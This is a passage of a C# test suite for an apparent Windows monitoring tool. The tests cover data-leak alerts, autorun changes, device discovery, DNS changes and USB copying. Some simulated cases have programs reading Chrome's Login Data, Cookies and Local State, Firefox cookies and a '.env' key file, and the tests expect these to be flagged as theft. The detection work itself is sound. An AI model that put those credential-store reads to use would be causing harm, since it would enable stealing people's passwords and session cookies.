        var bus = new SignalBus(store, () => new Config { LearningDays = 0 });
        int News() => store.Signals(0, 0, 500, 0, true).Count;
        var shelf = new Shelf(bus);
        shelf.Now["ivan|chat"] = "chat.exe"; shelf.Now["ivan|mail"] = "mail.exe"; shelf.Now["all|sound"] = "sound.exe";
        shelf.Tick(store);
        shelf = new Shelf(bus) { Hidden = k => k.StartsWith("ivan|") };
        shelf.Now["all|sound"] = "sound.exe";
        shelf.Tick(store); shelf.Tick(store);
        shelf = new Shelf(bus) { Hidden = k => k.StartsWith("ivan|") }; // and once more before anyone signs in
        shelf.Now["all|sound"] = "sound.exe";
        shelf.Tick(store);
        shelf.Hidden = _ => false;
        shelf.Now["ivan|chat"] = "chat.exe"; shelf.Now["ivan|mail"] = "other.exe"; shelf.Now["ivan|new"] = "new.exe";
        shelf.Tick(store);
        Check("after signing in only what really changed is news", News() == 2);
        shelf.Now.Remove("ivan|chat"); shelf.Tick(store); shelf.Now["ivan|chat"] = "chat.exe"; shelf.Tick(store);
        Check("an entry really taken away and put back is still news", News() == 3);
        store.Dispose();

        var look = new Dictionary<string, string>();
        Check("a person not signed in counts as not read", !AutorunWatcher.ReadPerson(new UserProfile("S-1-5-21-1", temp, null), look));
        var closed = Microsoft.Win32.Registry.CurrentUser.OpenSubKey("Software")!; closed.Dispose();
        Check("settings that went away while read too", !AutorunWatcher.ReadPerson(new UserProfile("S-1-5-21-1", temp, closed), look));
        Check("a signed-in person is read", AutorunWatcher.ReadPerson(new UserProfile("S-1-5-21-1", temp, Microsoft.Win32.Registry.CurrentUser), look));
        var sids = new HashSet<string> { "S-1-5-21-1" };
        Check("only that person's entries wait", AutorunWatcher.IsOf(sids, @"run|S-1-5-21-1\Software\Run|x") && !AutorunWatcher.IsOf(sids, @"run|S-1-5-21-12\Software\Run|x") &&
            !AutorunWatcher.IsOf(sids, @"run|HKLM\Software\Run|x") && !AutorunWatcher.IsOf(sids, @"service|S-1-5-21-1\x"));
        Check("a service copy written in full is the same service", AutorunWatcher.RunsTheSame(@"%SystemRoot%\system32\svchost.exe -k UnistackSvcGroup", windows + @"\system32\svchost.exe -k UnistackSvcGroup") &&
            !AutorunWatcher.RunsTheSame(@"%SystemRoot%\system32\svchost.exe -k UnistackSvcGroup", @"C:\x\svchost.exe -k UnistackSvcGroup"));
    }
    Check("Windows' own Userinit is not a change to report", AutorunWatcher.IsDefault("Userinit", windows + @"\system32\userinit.exe,") && !AutorunWatcher.IsDefault("Userinit", windows + @"\system32\userinit.exe,C:\x.exe") && AutorunWatcher.IsDefault("Shell", "explorer.exe") && !AutorunWatcher.IsDefault("Shell", @"C:\x\explorer.exe"));

    // --- The words of a leak ---
    {
        LeakText.Item F(string name, long? size, string? secret = null) => new(@"D:\t\" + name, secret, size);
        string Say(long sent, params LeakText.Item[] files) =>
            Lang.Pick(LeakText.What("a.exe", "b.exe → a.exe", files, sent, new[] { "203.0.113.5:443 – 1 KB" }, Array.Empty<LeakText.Part>(), null), "en");
        const long sent = 129 * 1024;
        var video = F("v.mp4", 159L << 20);
        Check("a big video does not fit", !LeakText.Fits(video, sent) && Say(sent, video).Contains("too little to hold any"));
        Check("a text can be packed first, a video cannot", LeakText.Fits(F("a.txt", 2 << 20), sent) && !LeakText.Fits(F("a.mp4", 2 << 20), sent));
        Check("an unknown size is never called safe", LeakText.Fits(F("a.mp4", null), sent) && Say(sent, F("a.mp4", null)).Contains("unknown size"));
        var mixed = Say(sent, video, F("small.pdf", 20_000));
        Check("the files that fit come first", mixed.Contains("1 of the files may have been sent whole") && mixed.IndexOf("small.pdf") < mixed.IndexOf("v.mp4"));
        var many = Say(sent, Enumerable.Range(0, 9).Select(i => F(i + ".pdf", 1000)).Append(F("k.env", 10, "KEYS")).ToArray());
        Check("a secret is named and listed first", many.Contains("among them: KEYS") && many.IndexOf("k.env") < many.IndexOf("0.pdf") && many.Contains("and 5 more"));
        var sizeFile = Path.Combine(Path.GetTempPath(), "messiah-size-" + Environment.ProcessId + ".txt");
        File.WriteAllText(sizeFile, new string('x', 3000));
        var sizePair = new KeyValuePair<string, string?>(sizeFile, "KEYS");
        Check("size: of a file that is there", LeakText.Measure(new[] { sizePair }).Single() is { Size: 3000, Gone: false });
        var sizeThen = LeakText.SizeOf(sizeFile);
        File.Delete(sizeFile);
        var sizeKept = LeakText.Measure(new[] { sizePair }, null, _ => sizeThen).Single();
        Check("size: deleted since, the size from when it was opened is told", sizeKept is { Size: 3000, Gone: true } && Say(sent, sizeKept).Contains("3 KB, no longer there"));
        var sizeLost = LeakText.Measure(new[] { sizePair }).Single();
        Check("size: deleted before it was seen says so, and nothing is concluded from the size", sizeLost is { Size: null, Gone: true } && Say(sent, sizeLost) is var sizeWords && sizeWords.Contains("deleted before its size") && sizeWords.Contains("size is not known") && !sizeWords.Contains("By size"));
        Check("size: a disk that is not there is not a deleted file", !LeakText.Measure(new[] { new KeyValuePair<string, string?>(@"\\server.example\a\b.txt", null) }).Single().Gone);
        var who = LeakText.Who(new[] { (@"D:\t\k.env", "reader.exe"), (@"D:\t\K.env", "reader.exe") }, new Dictionary<string, long> { ["sender.exe"] = 90 * 1024, ["reader.exe"] = 29 * 1024 });
        var team = Lang.Pick(LeakText.What("sh.exe", "sh.exe", new[] { F("k.env", 10, "KEYS") }, sent, new[] { "x" }, who, null), "en");
        Check("who opened and who sent is told", team.Contains("sh.exe and the programs it started") &&
            team.Contains("• reader.exe – files opened: 1, sent 29 KB\n• sender.exe – sent 90 KB, opened none"));
        var crowd = Say(sent, Enumerable.Range(0, 60).Select(i => F(i + ".jpg", 40 * 1024)).ToArray());
        Check("each may fit and still not all together", crowd.Contains("any of these files may") && crowd.Contains("not all of them together") && !many.Contains("not all of them together"));
        Check("how many can have gone together", LeakText.Together(Enumerable.Range(0, 9).Select(i => F(i + ".jpg", 50 * 1024)), sent) == 2);
        var half = Say(sent, F("r.pdf", 1000), F("o.pdf", 1000) with { Unread = true });
        Check("read and only opened are told apart", half.Contains("Read: 1. The other 1 were only opened") && half.Contains("o.pdf – 1 KB, only opened") && half.IndexOf("r.pdf") < half.IndexOf("o.pdf"));
        Check("a program that did it all alone gets no list", !many.Contains("Who did what"));
        Check("the program that started it is told", many.Contains("Started by: b.exe → a.exe"));
    }

    // --- A browser's files ---
    With((e, count) =>
    {
        const string chrome = @"C:\Users\X\AppData\Local\Google\Chrome\User Data\", fox = @"C:\Users\X\AppData\Roaming\Mozilla\Firefox\Profiles\a.default\";
        string Said(string field) => Lang.Pick((string)last![field]!, "en");
        var p = Start(e, 0, @"C:\Apps\helper.exe");
        e.Read(p, chrome + "Local State");
        Check("the key is not called passwords", count("secret", Severity.Red) == 1 && Said("title") == "helper.exe opened the key to the data of Chrome");
        Check("an installed program: importing is mentioned", Said("todo").Contains("import"));
        e.Read(p, chrome + @"Default\Login Data");
        Check("the passwords after the key are news", count("secret", Severity.Red) == 2 && Said("title").Contains("the passwords saved in Chrome"));
        e.Read(p, chrome + @"Default\Network\Cookies");
        Check("less than what was told is not", count("secret", Severity.Red) == 2);
        e.Read(p, fox + "cookies.sqlite");
        Check("another browser is, and both are named", count("secret", Severity.Red) == 3 && Said("title").Contains("the cookies of Firefox") && Said("why").Contains("(Chrome, Firefox)"));
        var script = Start(e, 0, @"C:\py\python.exe");
        e.Read(script, chrome + @"Default\Login Data");
        Check("a script gets no import excuse", count("secret", Severity.Red) == 4 && !Said("todo").Contains("import"));
        Check("other files of a browser are no secret", Rules.Secret(chrome + @"Default\History", "a.exe") == null && Rules.Secret(chrome + "Local State", "chrome.exe") == null);
    });

    // --- What devices say about themselves ---
    {
        var ip = System.Net.IPAddress.Parse("192.168.1.8");
        byte[] Label(string name) => name.Split('/').SelectMany(l => { var b = System.Text.Encoding.UTF8.GetBytes(l); return b.Prepend((byte)b.Length); }).Append((byte)0).ToArray();
        byte[] Record(string owner, byte type, byte[] data) =>
            Label(owner).Concat(new byte[] { 0, type, 0, 1, 0, 0, 0, 9, (byte)(data.Length >> 8), (byte)data.Length }).Concat(data).ToArray();
        byte[] Answer(params byte[][] records) => new byte[] { 0, 0, 0x84, 0, 0, 0, 0, (byte)records.Length, 0, 0, 0, 0 }.Concat(records.SelectMany(r => r)).ToArray();
        byte[] Text(params string[] kv) => kv.SelectMany(x => { var b = System.Text.Encoding.UTF8.GetBytes(x); return b.Prepend((byte)b.Length); }).ToArray();

        var mac = new DeviceNames.Said();
        DeviceNames.Mdns(mac, Answer(Record("8/1/168/192/in-addr/arpa", 12, Label("My-Mac/local")),
            Record("_airplay/_tcp/local", 12, Label("My Mac. Upstairs/_airplay/_tcp/local")), Record("x/_airplay/_tcp/local", 16, Text("model=Mac16,10", "md=0,1,2"))), ip);
        Check("a device's name, people's name and model are read", mac.Host == "My-Mac.local" && mac.Friendly == "My Mac. Upstairs" && mac.Model == "Mac16,10");
        var other = new DeviceNames.Said();
        DeviceNames.Mdns(other, Answer(Record("9/1/168/192/in-addr/arpa", 12, Label("Someone-else/local"))), ip);
        Check("what it says of another address is not its name", other.Host == null);
        var whole = Answer(Record("8/1/168/192/in-addr/arpa", 12, Label("My-Mac/local")), Record("a/local", 16, Text("model=x1")));
        for (var cut = 0; cut < whole.Length; cut++)
            DeviceNames.Mdns(new DeviceNames.Said(), whole[..cut], ip);
        DeviceNames.Mdns(new DeviceNames.Said(), new byte[] { 0, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0xC0, 12 }, ip);
        Check("a cut or looping answer does no harm", true);
        var tv = new DeviceNames.Said();
        DeviceNames.Page(tv, "HTTP/1.1 200 OK\r\nLOCATION: http://203.0.113.5/a.xml\r\n\r\n", ip);
        DeviceNames.Page(tv, "HTTP/1.1 200 OK\r\nLOCATION: file:///c:/x\r\n\r\n", ip);
        Check("a device cannot send us to another address", tv.Pages.Count == 0);
        DeviceNames.Page(tv, "HTTP/1.1 200 OK\r\nLocation: http://192.168.1.8:9197/dmr\r\n\r\n", ip);
        DeviceNames.Describe(tv, "<root><friendlyName>Tom &amp; Ana TV</friendlyName><modelName>UE43BU8072</modelName></root>");
        Check("its own description is read", tv.Pages.Count == 1 && tv.Friendly == "Tom & Ana TV" && tv.Model == "UE43BU8072");
        var none = new HashSet<string>();
        Check("the kind is guessed from the words", DeviceNames.KindOf("iPhone-na-Ana", none, "mdns", null) == "phone" && DeviceNames.KindOf("Watch", none, "mdns", null) == "watch" &&
            DeviceNames.KindOf("My-Mac Mac mini (2024)", none, "mdns", null) == "computer" && DeviceNames.KindOf("BRAVIA 4K UR3 KD-55AB1234", none, "mdns", null) == "tv" && DeviceNames.KindOf("x", none, "mdns", null) == null);
        Check("a board number is not shown as a model", DeviceNames.Models("J737AP") == null && DeviceNames.Models("KD-55AB1234") == "KD-55AB1234");
        Check("a long serial number is left out of the name", DeviceNames.Clean("Robot-0123456789ABCDEF0123456789ABCDEF.local") == "Robot" && DeviceNames.Clean("Living-room-TV") == "Living-room-TV");
        Check("marks that hide text are taken out", DeviceNames.Clean("An\u202Ea\u200B.local") == "Ana");
        var store = new Store(Path.Combine(temp, "names.db"));
        store.SetState("deviceNames", """{"02-00-00-00-00-01":{"Name":"Old","How":"mdns","At":"2026-12-25T00:00:00Z"}}""");
        DeviceNames.Load(store);
        DeviceNames.Give("02-00-00-00-00-01", "Ana's phone");
        DeviceNames.Load(store);
        var kept = DeviceNames.Get("02-00-00-00-00-01");
        Check("your name is kept next to its own", kept.Given == "Ana's phone" && kept.Name == "Old");
        DeviceNames.Give("02-00-00-00-00-01", " ");
        Check("and can be taken back", DeviceNames.Get("02-00-00-00-00-01") is { Given: null, Name: "Old" });
        store.Dispose();
    }

    // --- Your things, and who touched them ---
    With((e, count) =>
    {
        var reader = Start(e, 0, @"C:\Apps\reader.exe"); var thief = Start(e, 0, @"C:\Apps\thief.exe"); var friend = Start(e, 0, @"C:\Apps\friend.exe");
        for (var i = 0; i < 3; i++) e.Read(reader, docs + $"mine{i}.pdf");
        var folder = new GuardFolder { Path = @"C:\Kept", Kill = false, Allow = { @"C:\Apps\friend.exe" } };
        var cfg = new Config(); cfg.Guards.Add(folder); cfg.Guards.Add(new GuardFolder { Path = @"C:\Empty" });
        e.OnGuard(e.Find(thief)!, @"C:\Kept\a.txt", folder, false);
        e.OnGuard(e.Find(friend)!, @"C:\Kept\a.txt", folder, false);
        var all = System.Text.Json.JsonSerializer.SerializeToNode(Picture.Things(e, e.Bus.Store, cfg, 1))!;
        var personal = all["Personal"]!.AsArray();
        Check("your files: who opened them and how many", personal.Count == 1 && (string)personal[0]!["Name"]! == "reader.exe" && (long)personal[0]!["Opened"]! == 3);
        Check("nobody touched the passwords", all["Secrets"]!.AsArray().Count == 0);
        var who = all["Guards"]![0]!["Who"]!.AsArray();
        Check("a guarded folder: the stranger with its signal, the allowed one without", who.Count == 2 && (string)who[0]!["Name"]! == "thief.exe" && (long)who[0]!["Signal"]! > 0 && !(bool)who[0]!["Allowed"]!
            && (string)who[1]!["Name"]! == "friend.exe" && (bool)who[1]!["Allowed"]! && who[1]!["Signal"] == null);
        Check("the other folder is untouched", all["Guards"]![1]!["Who"]!.AsArray().Count == 0);
        Check("the signals about your things are there", all["Signals"]!.AsArray().Count == 1);
        // The same at a moment of the past: only what had happened by then.
        var piece = (int)(Traffic.SlotOf(DateTime.UtcNow) - Traffic.SlotOf(DateTime.Today.ToUniversalTime()));
        var then = System.Text.Json.JsonSerializer.SerializeToNode(Picture.Things(e, e.Bus.Store, cfg, 1, 0, piece))!;
        Check("up to this moment: the same, but not who only runs now", then["Personal"]!.AsArray().Count == 1 && then["Guards"]![0]!["Who"]!.AsArray().Count == 1 && then["Signals"]!.AsArray().Count == 1);
        var dayBefore = System.Text.Json.JsonSerializer.SerializeToNode(Picture.Things(e, e.Bus.Store, cfg, 1, 1, 280))!;
        Check("yesterday: nothing yet", dayBefore["Personal"]!.AsArray().Count == 0 && dayBefore["Guards"]![0]!["Who"]!.AsArray().Count == 0 && dayBefore["Signals"]!.AsArray().Count == 0);
        e.Visits.Count(@"C:\Kept", windows + @"\explorer.exe", @"C:\Kept\b.txt", DateTime.Now);
        e.Visits.Count(@"C:\Kept", windows + @"\System32\SearchIndexer.exe", @"C:\Kept\b.txt", DateTime.Now);
        var through = System.Text.Json.JsonSerializer.SerializeToNode(Picture.Things(e, e.Bus.Store, cfg, 1))!["Guards"]![0]!["Who"]!.AsArray();
        Check("Explorer is there with what it read, the search is not", through.Any(v => (string)v!["Name"]! == "explorer.exe" && (long)v["Opened"]! == 1 && (bool)v["Allowed"]!) && through.All(v => (string)v!["Name"]! != "searchindexer.exe"));
        var day = System.Text.Json.JsonSerializer.SerializeToNode(e.Traffic.Day(e.Bus.Store, DateTime.Today))!;
        Check("the time line has the day's signals", day["Signals"]!.AsArray().Count == 1 && day["Programs"]!.AsArray().Count == 1);
    });

    // --- When it happened, and showing a signal again ---
    With((e, count) =>
    {
        var parent = Start(e, 0, @"C:\Apps\app.exe");
        var reader = Start(e, parent, @"C:\Apps\reader.exe"); var sender = Start(e, parent, @"C:\Apps\sender.exe");
        e.OnSend(sender, Out1, 443, 7000);
        for (var i = 0; i < 5; i++) e.Read(reader, docs + $"again{i}.pdf");
        e.Stopped(reader, DateTime.Now);
        e.OnSend(sender, Out1, 443, 102_400);
        e.OnSend(sender, Out2, 443, 204_800);
        Check("a leak to show again", count("leak", Severity.Red) == 1);
        var id = (long)last!["id"]!;
        var replay = e.Bus.Store.Replay(id);
        Check("the replay knows who started whom", replay is { Chain: [.., { Name: "app.exe" }] });
        Check("what was opened, by whom, also when that one has ended", replay!.Steps.Where(s => s.Do == "open").ToList() is [{ Who: "reader.exe", N: 5, File: "again0.pdf", Secret: false }]);
        var sends = replay.Steps.Where(s => s.Do == "send").ToList();
        Check("only what was sent after that, and it comes later", sends.Count > 0 && sends.Sum(s => s.Bytes) == replay.To.Sum(t => t.Bytes) && sends.All(s => s.Who == "sender.exe" && s.At >= replay.Steps[0].At));
        Check("and where to, the most first", replay.To.Count > 0 && replay.To.Zip(replay.To.Skip(1)).All(x => x.First.Bytes >= x.Second.Bytes));
        var text = System.Text.Json.JsonSerializer.Serialize(replay);
        Check("no path of a whole file is in it", !text.Contains("again0.pdf\\") && !text.Contains(docs.Replace("\\", "\\\\") + "again0"));
        e.Traffic.Save(e.Bus.Store, now: true);
        var slot = DateTime.UtcNow.Ticks / TimeSpan.TicksPerMinute / Traffic.SlotMinutes;
        var times = e.Bus.Store.TimesOf(slot - 1, slot + 1).Select(t => t.What).ToList();
        Check("the time of day is kept by program", times.Where(t => t.Program == @"c:\apps\reader.exe").Sum(t => t.Personal) == 5 && times.Where(t => t.Program == @"c:\apps\sender.exe").Sum(t => t.Sent) == 7000 + 102_400 + 204_800);
        e.Read(sender, docs + "later.pdf");
        e.OnSend(sender, Out1, 443, 10);
        e.Traffic.Save(e.Bus.Store, now: true);
        Check("a second save adds to the same minutes", e.Bus.Store.TimesOf(slot - 1, slot + 2).Where(t => t.What.Program == @"c:\apps\sender.exe").Sum(t => t.What.Personal) == 1);
        {
            var counted = e.Traffic.Hours(e.Bus.Store).Sent.Sum();
            var again = Start(e, 0, @"C:\Apps\hours.exe");
            e.OnSend(again, Out1, 443, 40);
            e.OnSend(again, "192.168.1.9", 443, 1000);
            Check("the day by hours: the internet, at once", e.Traffic.Hours(e.Bus.Store).Sent.Sum() == counted + 40);
            e.Traffic.Save(e.Bus.Store, now: true);
            Check("the day by hours: saved, and not counted twice", e.Traffic.Hours(e.Bus.Store).Sent.Sum() == counted + 40 && Picture.Hours(e, e.Bus.Store, DateTime.Now).Length == 24);
        }
        Check("the window gets the day in pieces", System.Text.Json.JsonSerializer.Serialize(e.Traffic.Day(e.Bus.Store, DateTime.Today)).Contains("sender.exe"));
    });
    {
        var at = new DateTime(2026, 12, 30, 12, 0, 0);
        var sends = new Sends();
        for (var i = 0; i < 100_000; i++) sends.Add(at.AddSeconds(i), 3);
        Check("sending for a day stays short and complete", sends.Parts.Count <= 64 && sends.Parts.Sum(x => x.Bytes) == 300_000 && sends.Parts.Zip(sends.Parts.Skip(1)).All(x => x.First.At < x.Second.At));
        var many = Enumerable.Range(0, 3000).Select(i => new Replay.Step(at.AddSeconds(i), "open", "a.exe", "folder " + i % 7, 1)).ToList();
        Check("thousands of files become a few steps, none lost", Replay.Few(many) is { Count: <= 60 } few && few.Sum(s => s.N) == 3000);
        Check("too many places: the largest stay", Replay.Few(Enumerable.Range(0, 500).Select(i => new Replay.Step(at, "open", "a.exe", "folder " + i, i)).ToList()) is { Count: 60 } top && top.All(s => s.N >= 440));
        using var store = new Store(Path.Combine(temp, "times.db"));
        var slot = DateTime.UtcNow.Ticks / TimeSpan.TicksPerMinute / Traffic.SlotMinutes;
        // Two days of 40 programs that never rest: far more than a real computer.
        for (var s = 0; s < 576; s++)
            store.AddTimes(slot - s, Enumerable.Range(0, 40).Select(i => new Times($@"c:\program files\some company\program {i}\program{i}.exe", "x", 123_456 + s, 9_876_543 + s, i % 5, 0, 0, 0)));
        Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
        store.AddTimes(slot - 12 * 24 * 9, new[] { new Times("gone", "gone", 1, 1, 0, 0, 0, 0) });
        var id = store.AddSignal(new Signal { Time = DateTime.Now.AddDays(-400), Kind = "leak", Severity = Severity.Red, Title = "x", What = "", Why = "", Todo = "", Key = "old", Replay = new Replay() }, false);
        Check("a replay is kept with its signal", store.Replay(id) != null && store.Replay(id + 1) == null);
        store.Clean(DateTime.Now);
        Check("old times and replays go", store.Replay(id) == null && store.TimesOf(0, long.MaxValue) is { Count: 576 * 40 } rows && rows.All(r => r.What.Program != "gone"));
    }

    // --- Who is on the network ---
    using (var store = new Store(Path.Combine(temp, "lan.db")))
    {
        Presence.Load(store);
        var at = new DateTime(2026, 12, 25, 12, 0, 0);
        Presence.Note("Home|02-00-00-00-00-01", "192.168.1.5", at);
        Check("a device that answered is here, also while it sleeps a little", Presence.Here("Home|02-00-00-00-00-01", at.AddMinutes(10)));
        Check("and not here when silent for long", !Presence.Here("Home|02-00-00-00-00-01", at.AddMinutes(16)) && !Presence.Here("Home|none", at));
        Presence.Save(); Presence.Load(store);
        Check("when it was last seen is remembered", Presence.Get("Home|02-00-00-00-00-01") is { Ip: "192.168.1.5" } s && s.At == at);
        List<string> Hosts(string ip, int prefix) => Presence.Hosts(System.Net.IPAddress.Parse(ip), prefix);
        Check("only addresses of this network are asked", Hosts("192.168.1.7", 24) is { Count: 253 } h && h[0] == "192.168.1.1" && h[^1] == "192.168.1.254" && !h.Contains("192.168.1.7"));
        Check("a small network, a big one, a lone address", Hosts("10.0.0.5", 30).SequenceEqual(new[] { "10.0.0.6" }) && Hosts("10.1.2.3", 8).Count == 253 && Hosts("10.0.0.1", 32).Count == 0);
        Native.Reachable();
    }

    // --- DNS ---
    {
        string Dns(params string[] a) => DnsWatcher.Servers(a.Select(System.Net.IPAddress.Parse));
        Check("the same server listed twice is one", Dns("192.168.100.1", "fe80::1%12", "fe80::1%12") == Dns("fe80::1%18", "192.168.100.1"));
        var store = new Store(Path.Combine(temp, "dns.db"));
        var dns = new DnsWatcher(new SignalBus(store, () => new Config { LearningDays = 0 }));
        var both = Dns("192.168.100.1", "fe80::1");
        Check("a server that went missing is not news", dns.New("Wi-Fi", both, "192.168.100.1").Count == 0);
        Check("nor when it comes back", dns.New("Wi-Fi", "192.168.100.1", both).Count == 0);
        Check("another one is", dns.New("Wi-Fi", both, Dns("192.168.100.1", "203.0.113.5")).Single() == "203.0.113.5");
        store.Dispose();
    }

    // --- Packets told of after the end ---
    With((e, _) =>
    {
        var top = Start(e, 0, @"C:\Apps\host.exe");
        var quick = Start(e, top, @"C:\Apps\quick.exe");
        e.Stopped(quick, DateTime.Now);
        e.OnSend(quick, Out1, 443, 500);
        var seen = e.Programs();
        Check("a late packet belongs to the program that just ended", seen.Count(p => (int)p["pid"]! == quick) == 1 &&
            seen.Single(p => (int)p["pid"]! == quick) is var q && (string)q["name"]! == "quick.exe" && q["end"] != null);
        e.Forget(DateTime.Now.AddMinutes(1));
        Check("and is let go like any other", e.Programs().All(p => (int)p["pid"]! != quick));
        const int gone = 0x7FFFFFF0; // no process has this number
        e.OnSend(gone, Out1, 443, 500);
        Check("one never seen starting is shown as unknown", Lang.Pick((string)e.Programs().Single(p => (int)p["pid"]! == gone)["name"]!, "en") == "an unknown program");
        e.EndNameless();
        Check("and does not stay running for ever", e.Programs().Single(p => (int)p["pid"]! == gone)["end"] != null);
        Check("a running process is told apart from none", Native.Running(Environment.ProcessId) && !Native.Running(gone));
    });

    // --- Your files through other hands ---
    const int KB = 1024;
    string En(string column) => last == null ? "" : Lang.Pick((string)last[column]!, "en");
    With((e, count) =>
    {
        var p = Start(e, 0, @"C:\Apps\share.exe");
        e.OnAccept(p, Out1, 50001);
        e.OnSend(p, Out1, 50001, 900 * KB);
        Check("a server that read nothing of yours raises nothing", count("leak", Severity.Red) + count("leak", Severity.Yellow) == 0);
        for (var i = 0; i < 4; i++) e.Read(p, docs + $"p2p{i}.pdf");
        e.OnSend(p, Out1, 50001, 50 * KB);
        Check("a little to a peer is not yet a leak", count("leak", Severity.Red) == 0);
        e.OnSend(p, Out1, 50001, 90 * KB);
        Check("files taken by one that connected itself are a leak", count("leak", Severity.Red) == 1 && En("what").Contains("connected to the program themselves"));
    });
    With((e, count) =>
    {
        var p = Start(e, 0, @"C:\Apps\homeserver.exe");
        for (var i = 0; i < 4; i++) e.Read(p, docs + $"home{i}.pdf");
        e.OnAccept(p, "192.168.1.9", 50001);
        e.OnSend(p, "192.168.1.9", 50001, 900 * KB);
        Check("sharing with the network at home is not a leak", count("leak", Severity.Red) == 0);
    });
    With((e, count) =>
    {
        var packer = Start(e, 0, @"C:\Apps\pack.exe");
        var sender = Start(e, 0, @"C:\Apps\send.exe");
        var other = Start(e, 0, @"C:\Apps\other.exe");
        e.Follow(packer, @"C:\Apps\work\all.zip.tmp", 5);
        for (var i = 0; i < 5; i++) e.Read(packer, docs + $"zip{i}.pdf");
        e.Stopped(packer, DateTime.Now);
        e.OnSend(sender, Out1, 443, 300 * KB);
        e.Follow(sender, @"C:\Apps\work\all.zip", 1);
        Check("sent before the archive was opened does not count", count("leak", Severity.Red) == 0);
        e.Follow(other, @"C:\Apps\work\else.zip", 1);
        e.OnSend(other, Out1, 443, 300 * KB);
        Check("another archive is not yours", count("leak", Severity.Red) == 0);
        e.OnSend(sender, Out1, 443, 300 * KB);
        Check("an archive one program made and another sent is a leak", count("leak", Severity.Red) == 1 && (string)last!["process"]! == "send.exe");
        Check("the signal tells how the files got there", En("what").Contains("5 of your files reached it through another program") && En("what").Contains("pack.exe made the archive"));
    });
    With((e, count) =>
    {
        var maker = Start(e, 0, @"C:\Apps\empty.exe");
        var sender = Start(e, 0, @"C:\Apps\send.exe");
        e.Follow(maker, @"C:\Apps\work\setup.zip", 2);
        e.Follow(sender, @"C:\Apps\work\setup.zip", 1);
        e.OnSend(sender, Out1, 443, 900 * KB);
        Check("an archive with nothing of yours raises nothing", count("leak", Severity.Red) + count("leak", Severity.Yellow) == 0);
    });
    With((e, count) =>
    {
        var one = Path.Combine(temp, "one"); var two = Path.Combine(temp, "two");
        Directory.CreateDirectory(one); Directory.CreateDirectory(two);
        File.WriteAllText(Path.Combine(one, ".env"), "KEY=example"); File.WriteAllText(Path.Combine(two, "x"), "");
        var copier = Start(e, 0, @"C:\Apps\copy.exe"); var sender = Start(e, 0, @"C:\Apps\send.exe"); var third = Start(e, 0, @"C:\Apps\third.exe");
        e.Read(copier, Path.Combine(one, ".env"));
        e.Follow(copier, Path.Combine(two, ".env"), 5);
        File.WriteAllText(Path.Combine(two, ".env"), "something else entirely");
        e.Follow(third, Path.Combine(two, ".env"), 1);
        e.OnSend(third, Out1, 443, 300 * KB);
        Check("the same name with another size is not a copy", count("leak", Severity.Red) == 0);
        File.WriteAllText(Path.Combine(two, ".env"), "KEY=example");
        e.Follow(sender, Path.Combine(two, ".env"), 1);
        e.OnSend(sender, Out1, 443, 300 * KB);
        Check("a copy sent by another program is a leak", count("leak", Severity.Red) == 1 && En("what").Contains("copy.exe made a copy"));
    });
    With((e, count) =>
    {
        var parent = Start(e, 0, @"C:\Apps\app.exe");
        var a = Start(e, parent, @"C:\Apps\a.exe"); var b = Start(e, parent, @"C:\Apps\b.exe");
        e.Follow(a, @"C:\Apps\work\same.zip", 2);
        for (var i = 0; i < 5; i++) e.Read(a, docs + $"same{i}.pdf");
        e.Follow(b, @"C:\Apps\work\same.zip", 1);
        e.OnSend(b, Out1, 443, 300 * KB);
        Check("two parts of one program give one signal", count("leak", Severity.Red) == 1 && (string)last!["process"]! == "app.exe");
    });
    With((e, count) =>
    {
        var home = System.Net.IPAddress.Loopback;
        var reader = Start(e, 0, @"C:\Apps\reader.exe"); var relay = Start(e, 0, @"C:\Apps\relay.exe"); var browser = Start(e, 0, @"C:\Apps\web.exe");
        for (var i = 0; i < 4; i++) e.Read(reader, docs + $"hand{i}.pdf");
        // A page from a server on this computer: the browser connected, the reader only answers.
        e.OnAccept(reader, "127.0.0.1", 51000);
        e.OnSend(reader, "127.0.0.1", 51000, 500 * KB);
        e.OnReceive(browser, home, null, 500 * KB, 51000, 8000);
        e.OnSend(browser, Out1, 443, 300 * KB);
        Check("a page from a server on this computer is no leak by the browser", count("leak", Severity.Red) == 0);
        e.OnAccept(relay, "127.0.0.1", 52000);
        e.OnSend(reader, "127.0.0.1", 9050, 10 * KB);
        e.OnReceive(relay, home, null, 10 * KB, 9050, 52000);
        e.OnSend(relay, Out1, 443, 300 * KB);
        Check("a few KB handed over are not files", count("leak", Severity.Red) == 0);
        e.OnSend(reader, "127.0.0.1", 9050, 500 * KB);
        e.OnReceive(relay, home, null, 500 * KB, 9050, 52000);
        e.OnSend(relay, Out1, 443, 300 * KB);
        Check("files handed to another program that sends them are a leak", count("leak", Severity.Red) == 1 && (string)last!["process"]! == "relay.exe" &&
            En("what").Contains("reader.exe handed them to relay.exe"));
    });

    // --- Copying to a USB disk ---
    UsbDrives.Pretend('Q', true);
    signedBy.Clear();
    With((e, count) =>
    {
        var explorer = Start(e, 0, Path.Combine(windows, "explorer.exe"));
        void Copy(int from, int to) { for (var i = from; i < to; i++) { e.Read(explorer, docs + $"usb{i}.pdf"); e.Follow(explorer, $@"Q:\backup\usb{i}.pdf", 2); } }
        Copy(0, 6);
        e.Follow(explorer, @"Q:\backup\not-yours.pdf", 2);
        e.CheckUsb(DateTime.Now.AddSeconds(20));
        Check("a few files on a stick are no news", count("usb-copy", Severity.Yellow) == 0);
        Copy(6, 40);
        e.CheckUsb(DateTime.Now.AddSeconds(5));
        Check("while copying goes on it waits", count("usb-copy", Severity.Yellow) == 0);
        e.CheckUsb(DateTime.Now.AddSeconds(20));
        Check("many files copied to a USB disk, also by hand", count("usb-copy", Severity.Yellow) == 1 && En("what").Contains("copied 40 of your files to disk Q:") && En("what").Contains("ordinary copying"));
        Copy(40, 80);
        e.CheckUsb(DateTime.Now.AddSeconds(40));
        Check("not again within the hour", count("usb-copy", Severity.Yellow) == 1);
    });
    With((e, count) =>
    {
        var p = Start(e, 0, @"C:\Apps\grab.exe");
        e.Read(p, Path.Combine(temp, "one", ".env"));
        e.Follow(p, @"Q:\.env", 2);
        e.CheckUsb(DateTime.Now.AddSeconds(20));
        Check("one secret on a USB disk is red", count("usb-copy", Severity.Red) == 1);
        var z = Start(e, 0, @"C:\Apps\zip.exe");
        e.Follow(z, @"Q:\all.7z", 2);
        for (var i = 0; i < 12; i++) e.Read(z, docs + $"direct{i}.pdf");
        e.CheckUsb(DateTime.Now.AddSeconds(20));
